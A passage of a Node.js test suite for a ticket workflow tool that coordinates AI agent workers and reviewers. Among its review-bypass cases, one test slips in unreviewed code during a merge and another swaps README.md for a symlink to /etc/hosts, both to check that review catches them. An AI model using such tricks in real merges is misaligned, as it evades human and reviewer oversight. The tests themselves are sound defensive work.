  assert.match(r.k('next').out, new RegExp(`WAIT ${id} reviewer r1`));
  stop('r1', 'reviewer');
  assert.match(r.k('next').out, new RegExp(`REVIEW ${id} work round 1 resume r1`));
  assert.doesNotMatch(r.k('next').out, /without its step/);
  r.k('agent', id, 'reviewer', 'r1');
  stop('r1', 'reviewer');
  assert.match(r.k('next').out, /resume r1.*ended 2 times without its step/);
  const id2 = todo(r, 'Dua');
  started(r, id2);
  r.k('agent', id2, 'worker', 'w1');
  assert.match(stop('w1', 'worker'), /block/);
  assert.match(r.k('next').out, new RegExp(`WAIT ${id2} worker w1`));
  stop('w1', 'worker', true);
  assert.match(r.k('next').out, new RegExp(`WORK ${id2} resume w1`));
  r.k('agent', id2, 'worker', 'w1');
  assert.match(r.k('agent', id2, 'worker', 'w1', '--ended').out, /ENDED worker w1/);
  assert.doesNotMatch(r.k('next').out, new RegExp(`WAIT ${id2}`));
  assert.match(r.k('agent', id2, 'worker', 'w1', '--ended').out, /is not at work/);
});

test('REV-24: a land conflict in documentation only needs no new review; anything else does', () => {
  const run = (file, resolve) => {
    const r = repo();
    const a = todo(r, 'A');
    const b = todo(r, 'B', ['--milestone', 'current']);
    fs.mkdirSync(path.join(r.dir, 'docs/a'), { recursive: true });
    commit(r.dir, 'docs/a/.keep', '');
    fs.mkdirSync(path.join(r.dir, 'src/docs'), { recursive: true });
    commit(r.dir, 'src/docs/.keep', '');
    passed(r, a, { file, text: 'from a\n' });
    const wt = passed(r, b, { file, text: 'from b\n' });
    r.k('land');
    assert.match(r.k('land').out, /BACK \S+ conflict/, file);
    resolve(wt, () => spawnSync('git', ['merge', 'main'], { cwd: wt }));
    return { r, b, out: r.k('submit', b, W).out };
  };
  const both = (file) => (wt, merge) => { merge(); commit(wt, file, 'from a\nfrom b\n'); };
  for (const file of ['README.md', 'docs/a/guide.md']) {
    const { r, b, out } = run(file, both(file));
    assert.match(out, /PASSED \S+: the conflict was in documentation only/, file);
    assert.match(r.k('next').out, new RegExp(`^LAND ${b}`, 'm'));
    assert.match(r.k('land').out, /LANDED/);
  }
  const reviewed = {
    'code added': ['README.md', (wt, merge) => { merge(); commit(wt, 'code.js', 'const sneaked = 1;\n'); commit(wt, 'README.md', 'from a\nfrom b\n'); }],
    'another document changed': ['README.md', (wt, merge) => { merge(); commit(wt, 'docs/other.md', 'new\n'); commit(wt, 'README.md', 'from a\nfrom b\n'); }],
    'ticket text dropped': ['README.md', (wt, merge) => { merge(); commit(wt, 'README.md', 'from a\n'); }],
    'other text dropped': ['README.md', (wt, merge) => { merge(); commit(wt, 'README.md', 'from b\n'); }],
    'markers left in': ['README.md', (wt, merge) => { merge(); spawnSync('git', ['add', '-A'], { cwd: wt }); spawnSync('git', ['commit', '-qm', 'raw'], { cwd: wt }); }],
    'main not merged': ['README.md', (wt) => commit(wt, 'README.md', 'from b2\n')],
    'made a symlink': ['README.md', (wt, merge) => { merge(); fs.rmSync(path.join(wt, 'README.md')); fs.symlinkSync('/etc/hosts', path.join(wt, 'README.md')); spawnSync('git', ['commit', '-qam', 'link'], { cwd: wt }); }],
    'mdx': ['docs/p.mdx', both('docs/p.mdx')],
    'txt': ['docs/requirements.txt', both('docs/requirements.txt')],
    'docs inside source': ['src/docs/prompt.md', both('src/docs/prompt.md')],
    'code conflict': ['app.txt', both('app.txt')],
  };
  for (const [name, [file, resolve]] of Object.entries(reviewed)) assert.match(run(file, resolve).out, /REVIEW \S+: waits for its reviewer/, name);
});

test('REV-13: an unclosed block comment is not a label line', async () => {
  const r = repo();
  const id = todo(r);
  const wt = submitted(r, id, { file: 'code.js', text: 'const a = 1;\n' });
  commit(wt, 'code.js', 'const a = 1;\n/* TechDebt Planned cache: x\n');
  assert.match(r.k('verdict', id, 'pass', '--note', 'ok', R).out, /NO VERDICT/);
});

test('MODE: balanced reviews the result only, risk keeps the full path, safe asks for none', () => {
  const lines = ['--done-when', '- [ ] app.txt punya baris four', '--out-of-scope', 'Tidak mengubah check.js'];
  const work = (r, id) => {
    assert.equal(r.k('start', id).code, 0);
    const wt = path.join(r.dir, '.agent-tickets', 'worktrees', id);
    commit(wt, 'app.txt', 'one\ntwo\nthree\nfour\n');
    r.k('write', id, 'Handoff', 'Baris empat.', W);
    return r.k('submit', id, '--tests', 'node --test t.test.mjs', W).out;
  };
  const dod = (mode, ...risk) => {
    const r = repo({ mode });
    const id = todo(r);
    r.k('agent', id, 'worker', 'w1');
    return { r, id, propose: () => r.k('propose', id, ...lines, ...risk, W).out };
  };
  let x = dod('balanced');
  assert.match(x.propose(), /say what the ticket touches/);
  assert.match(x.r.k('brief', x.id, '--role', 'worker', W).out, /balanced mode: speed and care[\s\S]*at most about five/);
  x = dod('balanced', '--risk', 'none');
  assert.match(x.propose(), /balanced mode, its reviewer checks the result only/);
  assert.match(work(x.r, x.id), /REVIEW \S+: waits for its reviewer/);
  x.r.k('agent', x.id, 'reviewer', 'r1');
  const b = x.r.k('brief', x.id, '--role', 'reviewer', R).out;
  assert.match(b, /Strictness: balanced[\s\S]*Everything else passes with a note/);
  assert.doesNotMatch(b, /Strictness: safe|Sabotage check\*\*/);
  x = dod('balanced', '--risk', 'money,login');
  assert.match(x.propose(), /PROPOSED/);
  assert.match(fs.readFileSync(path.join(x.r.dir, '.agent-tickets', 'log', `${x.id}.jsonl`), 'utf8'), /"risk":"money,login"/);
  x = dod('safe');
  assert.match(x.propose(), /PROPOSED/);
  assert.doesNotMatch(x.r.k('brief', x.id, '--role', 'worker', W).out, /fast mode|balanced mode/);
  assert.match(repo({ mode: 'ngebut' }).k('next').out, /mode must be one of fast, balanced, safe/);
});

test('MODE-9, MIL-19: a prototype narrows what is a risk, and the current stage reaches the analyst', () => {
  const make = (settings) => {
    const r = repo(settings);
    const id = todo(r);
    r.k('agent', id, 'worker', 'w1');
    return { r, id, worker: () => r.k('brief', id, '--role', 'worker', W).out };
  };
  const lines = ['--done-when', '- [ ] app.txt punya baris four', '--out-of-scope', 'Tidak mengubah check.js', '--risk', 'none'];
  // balanced: the narrower list comes after the mode's own
  let x = make({ mode: 'balanced', prototype: true, current_stage: 'Pemilik diingatkan bot di Telegram' });
  assert.match(x.worker(), /balanced mode: speed and care[\s\S]*still a mock/);
  assert.doesNotMatch(x.worker(), /current stage/);
  assert.match(x.r.k('brief', '--role', 'analyst', '--job', 'tickets', { role: 'analyst' }).out, /current stage: Pemilik diingatkan bot di Telegram[\s\S]*LATER/);
  const review = (y, file) => {
    y.r.k('propose', y.id, ...lines, W);
    assert.equal(y.r.k('start', y.id).code, 0);
    commit(path.join(y.r.dir, '.agent-tickets', 'worktrees', y.id), file, 'one\ntwo\nthree\nfour\n');
    y.r.k('write', y.id, 'Handoff', 'Baris empat.', W);
    y.r.k('redproof', y.id, 'penjaga dirusak, tes merah', W);
    y.r.k('submit', y.id, '--tests', 'node --test t.test.mjs', W);
    y.r.k('agent', y.id, 'reviewer', 'r1');
    return y.r.k('brief', y.id, '--role', 'reviewer', R).out;
  };
  assert.match(review(x, 'app.txt'), /Strictness: balanced[\s\S]*A prototype: judge what stays/);
  // the two grounds of a prototype, refused elsewhere
  assert.match(x.r.k('verdict', x.id, 'reject', '--grounds', 'visibility,rule-in-mock', '--note', 'tamu melihat nomor orang lain', R).out, /REJECTED/);
  const plain = make({ mode: 'balanced' });
  review(plain, 'app.txt');
  assert.match(plain.r.k('verdict', plain.id, 'reject', '--grounds', 'visibility', '--note', 'x', R).out, /a rejection cites the DoD \(REV-1\)(?!.*visibility)/);
  // a change on a sensitive path is judged safe, prototype or not (MODE-5)
  x = make({ mode: 'balanced', prototype: true, sensitive_paths: ['app.txt'] });
  assert.match(review(x, 'app.txt'), /Strictness: safe[\s\S]*A prototype: judge what stays/);
  // a named risk keeps the full review, still aimed at what outlives the mock
  x = make({ mode: 'balanced', prototype: true });
  assert.match(x.r.k('propose', x.id, ...lines.slice(0, -1), 'permission', W).out, /PROPOSED/);
  x.r.k('agent', x.id, 'reviewer', 'r1');
  assert.match(x.r.k('brief', x.id, '--role', 'reviewer', R).out, /A prototype: how deep the DoD goes/);
  // an amend asks the risk again, so the worker gets the list again (MODE-7)
  x = make({ mode: 'balanced', prototype: true });
  x.r.k('propose', x.id, ...lines, W);
  x.r.k('start', x.id);
  assert.doesNotMatch(x.worker(), /When is it a risk\?/);
  assert.match(x.r.k('amend', x.id, '--words', 'tambah baris').out, /AMENDED/);
  x.r.k('agent', x.id, 'worker', 'w1');
  assert.match(x.worker(), /When is it a risk\?[\s\S]*still a mock/);
  assert.doesNotMatch(x.worker(), /DOD-SEALED`\)|short DoD/);
  // safe mode ignores it, and says so
  x = make({ mode: 'safe', prototype: true });
  assert.doesNotMatch(x.worker(), /still a mock/);
  assert.match(x.r.k('next').out, /NOTE .*prototype is true and mode is safe/);
  // unset: nothing is printed
  x = make({ mode: 'balanced' });
  assert.doesNotMatch(x.worker(), /still a mock/);
});

test('MODE-7: an amend asks the risk again, and a named risk stays', () => {
  const lines = ['--done-when', '- [ ] app.txt punya baris four', '--out-of-scope', 'Tidak mengubah check.js'];
  const make = (settings) => {
    const r = repo({ mode: 'balanced', ...settings });
    const id = todo(r);
    r.k('agent', id, 'worker', 'w1');
    return { r, id, propose: (risk) => r.k('propose', id, ...lines, '--risk', risk, W).out };
  };
  // a named risk cannot be taken back
  let x = make();
  assert.match(x.propose('money'), /PROPOSED/);
  x.r.k('agent', x.id, 'reviewer', 'r1');
  x.r.k('dod-verdict', x.id, 'return', '--note', 'kurang', R);
  assert.match(x.propose('none'), /PROPOSED/);
  // an amend clears "no risk"
  x = make();
  assert.match(x.propose('none'), /READY/);
  x.r.k('start', x.id);
  const wt = path.join(x.r.dir, '.agent-tickets', 'worktrees', x.id);
  commit(wt, 'app.txt', 'one\ntwo\nthree\nfour\n');
  x.r.k('write', x.id, 'Handoff', 'Baris empat.', W);
  assert.match(x.r.k('amend', x.id, '--words', 'tambah pembayaran').out, /AMENDED/);
  x.r.k('agent', x.id, 'worker', 'w1');
  assert.match(x.r.k('submit', x.id, '--tests', 'node --test t.test.mjs', W).out, /propose the amended DoD first/);
  assert.match(x.propose('money'), /PROPOSED/);
  assert.match(repo({ mode: 'balanced' }).k('next').out, /NOTE .*sensitive_paths is empty/);
});

// ----- fast mode: a ticket's way, waves (MODE-2, MODE-4..14) -----

const AN = { role: 'analyst' };
// MODE-6: words that belong to the other modes. No text or command output on a
// fast board holds them; rule ids such as (DOD-25) are not words.
const STALE = /\brisk|reviewer|red-?proof|sabotage|depth of proof|\bDoD\b(?!-\d)|reuse|\bgates?\b|light ticket|sensitive|\breject|TechDebt Shortcut (?!release)|\bbalanced\b|\bsafe mode|(other|another) modes?\b/i;
// A worker is told of no way to ask, either.
const NO_ASK = /agt question new/;
// Checks everything agt prints on this board from here on.
const pure = (r) => {
  const k = r.k;
  r.k = (...a) => {
    const o = k(...a);
    assert.doesNotMatch(o.out, STALE, `agt ${a.filter((x) => typeof x === 'string').join(' ')}`);
    return o;
  };
  return r;
};
// A ticket on a fast board, worked by its own worker; returns what submit said.
function fastWork(r, id, w, { file = `${id}.txt`, text = 'x\n', tests = 'node --test t.test.mjs' } = {}) {
  const me = { role: 'worker', agent: w };
  if (!fs.existsSync(wtOf(r, id))) assert.equal(r.k('start', id).code, 0);
  r.k('agent', id, 'worker', w);
  commit(wtOf(r, id), file, text);
  r.k('write', id, 'Handoff', 'Ditambah.', me);
  return r.k('submit', id, '--tests', tests, me).out;
}
const fastLand = (r, id, w, o) => {
  assert.match(fastWork(r, id, w, o), /PASSED/);
  const out = r.k('land').out;
  assert.match(out, new RegExp(`LANDED ${id}`));
  return out;
};
const msOf = (r, id) => fs.readFileSync(ticketFile(r, id), 'utf8').match(/MS-\d+/)[0];
const wave = (r, ...a) => r.k('milestone', 'wave', ...a, typeof a.at(-1) === 'object' ? {} : AN);

// Closes the open wave of a board without full tests.
const closeWave = (r, m) => { wave(r, m, 'swept'); wave(r, m, 'tried', 'jalan'); return r.k('milestone', 'wave', m, 'closed').out; };

test('MODE-2/4/5/8 fast: money on a sensitive path goes todo to done with fixed lines, no risk, no reviewer, no red-proof', () => {
  const r = pure(repo({ mode: 'fast', sensitive_paths: ['**'], light_max_files: 1, prototype: true }));
  assert.doesNotMatch(r.k('next').out, /NOTE/);
  const o = r.k('new', 'Bayar denda', '--todo', '--milestone', 'next', '--request', 'Uang denda dibayar sampai layar.', AN).out;
  const id = idOf(o);
  assert.match(o, new RegExp(`SEALED ${id} [0-9a-f]{16}\nREADY ${id}: the foreman starts it`));
  const file = fs.readFileSync(ticketFile(r, id), 'utf8');
  assert.match(file, /- \[ \] Alur utamanya jalan dan satu tesnya hijau\.\n- \[ \] Pemeriksaan proyek lolos\.\n\n## Out of scope\n\n\S/);
  assert.match(r.k('next').out, new RegExp(`^START ${id}$`, 'm'));
  // the seal holds
  assert.match(r.k('write', id, 'Request', 'lain', AN).out, /Request is sealed/);
  r.k('start', id);
  assert.match(r.k('next').out, new RegExp(`^WORK ${id} new model=sonnet started$`, 'm'));
  r.k('agent', id, 'worker', 'w1');
  const b = r.k('brief', id, '--role', 'worker', W).out;
  assert.match(b, /Fast mode: make the main path work[\s\S]*`Assumption`[\s\S]*NOT-DONE/);
  assert.doesNotMatch(b, NO_ASK);
  assert.doesNotMatch(b, /still a mock|A prototype|\bGap\b.*agt question/);
  noVar(b);
  const end = r.k('subagent-stop', { input: JSON.stringify({ cwd: r.dir, agent_type: 'agent-tickets:worker', agent_id: 'w1' }) }).out;
  assert.match(end, /agt submit[\s\S]*NOT-DONE/);
  assert.doesNotMatch(end, NO_ASK);
  // it cannot ask
  assert.match(r.k('question', 'new', 'Boleh?', '--ticket', id, W).out, /nothing in it waits for the owner/);
  commit(wtOf(r, id), 'a.txt', 'x\n');
  commit(wtOf(r, id), 'b.txt', '// ' + 'Assumption ABC234: denda dibayar penuh\n');
  // a contract changed by hand is refused
  const f = ticketFile(r, id);
  const was = fs.readFileSync(f, 'utf8');
  fs.writeFileSync(f, was.replace('Pemeriksaan proyek lolos', 'Apa saja'));
  r.k('write', id, 'Handoff', 'Ditambah.', W);
  assert.match(r.k('submit', id, '--tests', 'none', W).out, /REFUSED .*contract changed after the seal/);
  fs.writeFileSync(f, fs.readFileSync(f, 'utf8').replace('Apa saja', 'Pemeriksaan proyek lolos'));
  assert.match(r.k('submit', id, '--tests', 'node --test t.test.mjs', W).out, /PASSED \S+: its tests are green/);
  const l = r.k('land').out;
  assert.match(l, /LANDED[\s\S]*ASSUMPTION ABC234 .*report of the wave[\s\S]*WAVE-LANDED/);
  assert.doesNotMatch(l, /RAISED|FULLTESTS|GATE/);
  assert.equal(phase(r, id), 'done done');
  assert.doesNotMatch(r.k('history', id).out, /redproof|reviewer|raise/);
});

test('MODE-2 fast: the fixed lines follow the language or the settings; a light ticket is not raised; without any test nothing is handed over', () => {
  const make = (settings) => { const r = repo({ mode: 'fast', ...settings }); return { r, id: todo(r, 'A', ['--light']) }; };
  assert.match(fs.readFileSync(ticketFile(...Object.values(make({ language: 'English' }))), 'utf8'), /- \[ \] The main path works/);
  assert.match(fs.readFileSync(ticketFile(...Object.values(make({ language: 'Deutsch', fast_done_when: ['Es geht.', 'Alles gruen.'], fast_out_of_scope: 'Alles andere.' }))), 'utf8'), /- \[ \] Es geht\.\n- \[ \] Alles gruen\.\n\n## Out of scope\n\nAlles andere\./);
  const { r, id } = make({ light_max_files: 0, sensitive_paths: ['**'] });
  assert.match(fastLand(r, id, 'w1'), /LANDED/);
  const y = make({ fast_test_command: '' });
  assert.match(fastWork(y.r, y.id, 'w1', { tests: 'none' }), /its test decides: name one/);
  assert.doesNotMatch(fs.readFileSync(path.join(repo().dir, '.agent-tickets', 'settings.json'), 'utf8'), /fast_done_when/);
});

test('MODE-10 fast: one ticket, one new worker; land sends a conflict back to the same one', () => {
  const r = pure(repo({ mode: 'fast' }));
  const a = todo(r, 'A');
  const b = todo(r, 'B', ['--same-as', a, '--related', a]);
  r.k('start', b);
  fastLand(r, a, 'w1', { file: 'app.txt', text: 'satu\ntwo\nthree\n' });
  // w1 is idle and served a related ticket: not named
  const n = r.k('next').out;
  assert.match(n, new RegExp(`^WORK ${b} new model=sonnet started$`, 'm'));
  assert.match(fastWork(r, b, 'w2', { file: 'app.txt', text: 'uno\ntwo\nthree\n' }), /PASSED/);
  assert.match(r.k('land').out, /BACK \S+ conflict/);
  assert.match(r.k('next').out, new RegExp(`^WORK ${b} resume w2 land sent it back`, 'm'));
  const br = r.k('brief', b, '--role', 'worker', { role: 'worker', agent: 'w2' }).out;
  assert.match(br, /keep what both sides meant[\s\S]*use main's and\s+delete your own/);
  assert.doesNotMatch(br, STALE);
});

// A fast wave of tickets, each in the group of an earlier one or on its own:
// groups([null, 0, 0]) is three tickets, the last two in the group of the first.
function groups(r, shape, blocked = {}) {
  const ids = [];
  for (const [i, g] of shape.entries()) {
    const o = r.k('new', `T${i + 1}`, '--request', 'Jalan.', '--todo', ...(i ? ['--same-as', ids[0]] : ['--milestone', 'next']), ...(g === null ? [] : ['--group', ids[g]]), ...(blocked[i] === undefined ? [] : ['--blocked-by', ids[blocked[i]]]), AN);
    assert.equal(o.code, 0, o.out);
    ids.push(idOf(o.out));
  }
  return ids;
}
const has = (out, line) => assert.match(out, new RegExp(`^${line}`, 'm'));
const hasNot = (out, line) => assert.doesNotMatch(out, new RegExp(`^${line}`, 'm'));

test('MODE-15 fast: one worker takes a group of three in order while another group runs beside it; what waits takes no place', () => {
  const r = pure(repo({ mode: 'fast', full_test_command: '', max_parallel: 2 }));
  const [a1, a2, a3, b1, b2] = groups(r, [null, 0, 0, null, 3], { 2: 1 }); // a3 builds on a2
  assert.match(wave(r, msOf(r, a1), 'planned').out, new RegExp(`GROUPS ${a1} ${a2} ${a3} \\| ${b1} ${b2};`));
  let n = r.k('next').out;
  has(n, `START ${a1}`); has(n, `START ${b1}`);
  has(n, `HELD ${a2}: ${a1} of its group goes first`);
  hasNot(n, `START ${a2}`); hasNot(n, `START ${b2}`);
  r.k('start', a1); r.k('agent', a1, 'worker', 'w1');
  r.k('start', b1); r.k('agent', b1, 'worker', 'w2');
  n = r.k('next').out;
  has(n, `HELD ${a2}: worker w1 of its group is on ${a1}; this one comes after it`);
  has(n, 'BUSY');
  assert.match(r.k('start', a2).out, /waits for the worker of its group/);
  assert.match(r.k('status').out, /ACTIVE 2\/2/);
  // handed over: the next one starts without waiting for land
  assert.match(fastWork(r, a1, 'w1'), /PASSED/);
  n = r.k('next').out;
  has(n, `LAND ${a1}`); has(n, `START ${a2}`);
  r.k('start', a2);
  has(r.k('next').out, `WORK ${a2} resume w1 after ${a1} started$`);
  // the hook records the worker sent on, before it reads its brief
  const hook = { tool_name: 'SendMessage', cwd: r.dir, tool_input: { to: 'w1', message: `Ticket ${a2}. Work stage in ${wtOf(r, a2)}. started.` } };
  r.k('agent', '--hook', { input: JSON.stringify(hook) });
  has(r.k('next').out, `WAIT ${a2} worker w1`);
  const b = r.k('brief', a2, '--role', 'worker', { role: 'worker', agent: 'w1' }).out;
  assert.match(b, /You come from another ticket[\s\S]*no template/);
  assert.doesNotMatch(r.k('brief', b1, '--role', 'worker', { role: 'worker', agent: 'w2' }).out, /You come from another ticket/);
  assert.match(fastWork(r, a2, 'w1'), /PASSED/);
  // a3 builds on a2: not before that one is in main
  hasNot(r.k('next').out, `(START|HELD) ${a3}`);
  r.k('land'); r.k('land');
  n = r.k('next').out;
  has(n, `START ${a3}`); has(n, `HELD ${b2}: worker w2`);
  r.k('start', a3);
  has(r.k('next').out, `WORK ${a3} resume w1 after ${a2} started$`);
});

test('MODE-15 fast: a fourth ticket is refused in a group, a worker with three tickets or over its limit is not named again', () => {
  const r = pure(repo({ mode: 'fast', full_test_command: '' }));
  const [a, b, d] = groups(r, [null, 0, 0]);
  const o = r.k('new', 'Keempat', '--request', 'x', '--todo', '--same-as', a, '--group', b, AN);
  assert.equal(o.code, 1);
  assert.match(o.out, /a group holds at most 3/);
  const e = todo(r, 'Keempat', ['--same-as', a]);
  assert.equal(r.k('set', e, `group=${a}`, AN).code, 1);
  fastLand(r, a, 'wm15');
  // over the limit
  const dir = path.join(CLAUDE, 'projects', '-x-mode15', 's', 'subagents');
  fs.mkdirSync(dir, { recursive: true });
  const size = (n) => fs.writeFileSync(path.join(dir, 'agent-wm15.jsonl'), JSON.stringify({ type: 'assistant', message: { role: 'assistant', model: 'claude-sonnet-5-5', usage: { input_tokens: 10, cache_read_input_tokens: n, output_tokens: 1 } } }) + '\n');
  size(95000);
  r.k('start', b);
  has(r.k('next').out, `WORK ${b} new model=sonnet \\(not wm15: its context, 95k, is over fast_worker_context_max 90k\\) started`);
  size(80000);
  has(r.k('next').out, `WORK ${b} resume wm15 after ${a} \\(.*80k`);
  // three tickets, one of them cancelled since: the group has room, the worker has not
  fastLand(r, b, 'wm15');
  r.k('start', d); r.k('agent', d, 'worker', 'wm15');
  r.k('cancel', d, '--words', 'batal');
  assert.equal(r.k('set', e, `group=${a}`, AN).code, 0);
  r.k('start', e);
  has(r.k('next').out, `WORK ${e} new model=sonnet \\(not wm15: it has had 3 tickets of the wave\\) started`);
  assert.doesNotMatch(fs.readFileSync(path.join(repo().dir, '.agent-tickets', 'settings.json'), 'utf8'), /fast_worker_context_max/);
});

test('MODE-15 fast: a ticket that stops in the middle holds nothing of its group: the rest goes to a new worker', () => {
  const r = pure(repo({ mode: 'fast', full_test_command: '' }));
  const [a, b, d] = groups(r, [null, 0, 0], { 2: 1 });
  fastLand(r, a, 'w1');
  r.k('start', b); r.k('agent', b, 'worker', 'w1');
  r.k('stop', b, '--stopped', 'buntu');
  has(r.k('next').out, `START ${d}`); // though it builds on b
  assert.equal(r.k('start', d).code, 0);
  has(r.k('next').out, `WORK ${d} new model=sonnet \\(not w1: it stopped on ${b}\\) started`);
  fastLand(r, d, 'w2');
  has(r.k('next').out, `SWEEP ${msOf(r, a)}`);
});

test('MODE-15 fast: land sends the first ticket back while its worker is on the second: it finishes that one, then this, then the third', () => {
  const r = pure(repo({ mode: 'fast', full_test_command: '', max_parallel: 2 }));
  const [a, b, d, x, y] = groups(r, [null, 0, 0, null, null]);
  assert.match(fastWork(r, x, 'w9', { file: 'app.txt', text: 'x\ntwo\nthree\n' }), /PASSED/);
  assert.match(fastWork(r, a, 'w1', { file: 'app.txt', text: 'a\ntwo\nthree\n' }), /PASSED/);
  r.k('start', b); r.k('agent', b, 'worker', 'w1');
  assert.match(r.k('land').out, /LANDED/);
  assert.match(r.k('land').out, new RegExp(`BACK ${a} conflict`));
  let n = r.k('next').out;
  has(n, `WAIT ${b} worker w1`);
  has(n, `HELD ${a}: its worker w1 is on ${b} and comes back to this one after it`);
  has(n, `HELD ${d}: worker w1`);
  has(n, `START ${y}`); // one worker, one place
  // the guard lets the worker write where it is at work, not in the older ticket
  const edit = (id) => sh(r.dir, AGT, ['guard'], { input: JSON.stringify({ cwd: r.dir, agent_id: 'w1', agent_type: 'agent-tickets:worker', tool_name: 'Edit', tool_input: { file_path: path.join(wtOf(r, id), 'app.txt') } }) }).out;
  assert.equal(edit(b).trim(), '');
  assert.match(edit(a), /deny/);
  assert.match(fastWork(r, b, 'w1'), /PASSED/);
  n = r.k('next').out;
  has(n, `WORK ${a} resume w1 land sent it back`);
  has(n, `HELD ${d}`);
  hasNot(n, `START ${d}`);
  r.k('agent', a, 'worker', 'w1');
  assert.equal(edit(a).trim(), '');
  sh(wtOf(r, a), 'git', ['merge', '-q', 'main']);
  assert.match(fastWork(r, a, 'w1', { file: 'app.txt', text: 'x a\ntwo\nthree\n' }), /PASSED/);
  has(r.k('next').out, `START ${d}`);
  r.k('start', d);
  has(r.k('next').out, `WORK ${d} resume w1 after`);
});

test('MODE-15 fast: groups are of one wave: the next wave and a merge ticket get new workers; elsewhere there are none', () => {
  const r = pure(repo({ mode: 'fast', full_test_command: '' }));
  const [a] = groups(r, [null]);
  const m1 = msOf(r, a);
  fastLand(r, a, 'w1');
  const merge = todo(r, 'Satukan', ['--milestone', m1]);
  r.k('start', merge);
  has(r.k('next').out, `WORK ${merge} new model=sonnet started`);
  fastLand(r, merge, 'w2');
  closeWave(r, m1);
  const later = idOf(r.k('new', 'Lanjutan', '--request', 'x', '--todo', '--milestone', 'next', '--group', a, AN).out);
  r.k('start', later);
  has(r.k('next').out, `WORK ${later} new model=sonnet started`);
  const s = repo({ mode: 'balanced' });
  assert.match(s.k('new', 'B', '--request', 'x', '--group', todo(s, 'A'), AN).out, /only in fast mode/);
  assert.match(s.k('set', todo(s, 'C'), 'group=none', AN).out, /unknown key "group"; keys: title, type, light,/);
});

test('MODE-11/12/14 fast: a wave with no duplicates closes with no ticket, and the next starts without the owner', () => {
  const r = pure(repo({ mode: 'fast', max_parallel: 9 }));
  const [a, b, later] = ['A', 'B', 'C'].map((x) => idOf(r.k('new', x, '--request', `${x} jalan.`, AN).out));
  assert.match(r.k('next').out, /NEXT-WAVE none yet: 3 ticket\(s\) in backlog.*at most 5 tickets/);
  const tb = r.k('brief', '--role', 'analyst', '--job', 'tickets', AN).out;
  assert.match(tb, /Wave: none is open[\s\S]*## Choosing the wave/);
  assert.doesNotMatch(tb, STALE);
  r.k('move', a, 'todo', '--milestone', 'next', AN);
  const m1 = msOf(r, a);
  // nothing starts while the analyst still chooses
  assert.doesNotMatch(r.k('next').out, /^START/m);
  r.k('move', b, 'todo', '--milestone', m1, AN);
  assert.match(wave(r, m1, 'planned').out, /PLANNED .*2 ticket\(s\), 1 left/);
  assert.match(r.k('next').out, new RegExp(`START ${a}\nSTART ${b}`));
  assert.doesNotMatch(r.k('next').out, /NEXT-WAVE/);
  fastLand(r, a, 'w1');
  assert.doesNotMatch(r.k('next').out, /SWEEP/);
  assert.match(wave(r, m1, 'swept').out, /at step work, not sweep/);
  fastLand(r, b, 'w2');
  let n = r.k('next').out;
  assert.match(n, new RegExp(`^SWEEP ${m1}: 2 ticket`, 'm'));
  assert.doesNotMatch(n, /GATE|FULLTESTS|TRY|REPORT|NEXT-WAVE/);
  assert.match(r.k('brief', '--role', 'analyst', '--job', 'sweep', AN).out, new RegExp(`step sweep[\\s\\S]*${a} \\[done\\] A[\\s\\S]*mean the same`));
  assert.equal(r.k('milestone', 'wave', m1, 'swept', W).code, 6);
  const commits = r.git('rev-list', '--count', 'HEAD').out;
  assert.match(wave(r, m1, 'swept').out, /nothing means the same/);
  assert.equal(r.git('rev-list', '--count', 'HEAD').out, commits);
  assert.match(r.k('next').out, new RegExp(`^FULLTESTS ${m1}`, 'm'));
  assert.match(r.k('fulltest', m1).out, /FULLTESTS PASS[\s\S]*NEXT agt next/);
  assert.match(r.k('next').out, new RegExp(`^TRY ${m1}: full tests green`, 'm'));
  assert.match(wave(r, m1, 'closed').out, /closes a wave|not close/);
  // what is broken goes into the next wave
  const bug = idOf(r.k('new', 'Layar kosong', '--type', 'bug', '--request', 'Tampil.', '--repro', '1. buka', '--todo', '--milestone', 'next', AN).out);
  const m2 = msOf(r, bug);
  assert.ok(m2 > m1);
  wave(r, m1, 'tried', 'A jalan; layar B kosong');
  assert.match(r.k('next').out, new RegExp(`^REPORT ${m1}`, 'm'));
  for (const a of [['status'], ['milestone', 'show', m1], ['show', b], ['ls', '--all'], ['workers'], ['labels'], ['doctor']]) r.k(...a);
  assert.match(r.k('milestone', 'pass', m1, '--words', 'ok').out, /is a wave/);
  assert.doesNotMatch(r.k('questions').out, new RegExp(m1));
  assert.equal(r.k('milestone', 'wave', m1, 'closed', AN).code, 6);
  assert.match(r.k('milestone', 'wave', m1, 'closed').out, /WAVE-CLOSED[\s\S]*IN-MAIN[\s\S]*full tests green[\s\S]*TRIED A jalan; layar B kosong/);
  n = r.k('next').out;
  assert.match(n, new RegExp(`^NEXT-WAVE ${m2}: 1 ticket\\(s\\) in backlog.*at most 10`, 'm'));
  assert.doesNotMatch(n, /OWNER|GATE/);
  r.k('move', later, 'todo', '--milestone', 'next', AN);
  assert.equal(msOf(r, later), m2);
  assert.match(r.k('next').out, new RegExp(`START ${later}\nSTART ${bug}`));
});

test('MODE-12 fast: duplicates become one merge ticket in the same wave, for a new worker; later waves wait for the sweep', () => {
  const r = pure(repo({ mode: 'fast', full_test_command: '' }));
  const a = todo(r, 'A');
  const m1 = msOf(r, a);
  r.k('milestone', 'new', AN);
  const m2 = r.k('milestone', 'ls').out.match(/MS-\d+/g).at(-1);
  const b = todo(r, 'B', ['--milestone', m2]);
  assert.doesNotMatch(r.k('next').out, new RegExp(`START ${b}`));
  fastLand(r, a, 'w1');
  assert.match(r.k('next').out, new RegExp(`^SWEEP ${m1}`, 'm'));
  assert.match(wave(r, m1, 'swept', b).out, /no open ticket of/);
  const merge = todo(r, 'Satukan', ['--milestone', m1, '--type', 'task']);
  assert.match(wave(r, m1, 'swept', merge).out, new RegExp(`${merge} merges`));
  const n = r.k('next').out;
  assert.match(n, new RegExp(`^START ${merge}$`, 'm'));
  assert.doesNotMatch(n, new RegExp(`SWEEP|TRY|START ${b}`));
  r.k('start', merge);
  assert.match(r.k('next').out, new RegExp(`^WORK ${merge} new model`, 'm'));
  fastLand(r, merge, 'w2');
  assert.match(r.k('next').out, new RegExp(`^TRY ${m1}: no full_test_command`, 'm')); // not swept again
  wave(r, m1, 'tried', 'jalan');
  r.k('milestone', 'wave', m1, 'closed');
  assert.match(r.k('next').out, new RegExp(`^START ${b}$`, 'm'));
});

test('MODE-13 fast: a NOT-DONE ticket holds neither the others, nor its wave, nor the next; what waits for it does not either', () => {
  const r = pure(repo({ mode: 'fast', full_test_command: '', max_parallel: 1 }));
  const bad = todo(r, 'Gagal');
  const m1 = msOf(r, bad);
  const ok = todo(r, 'Baik', ['--milestone', m1]);
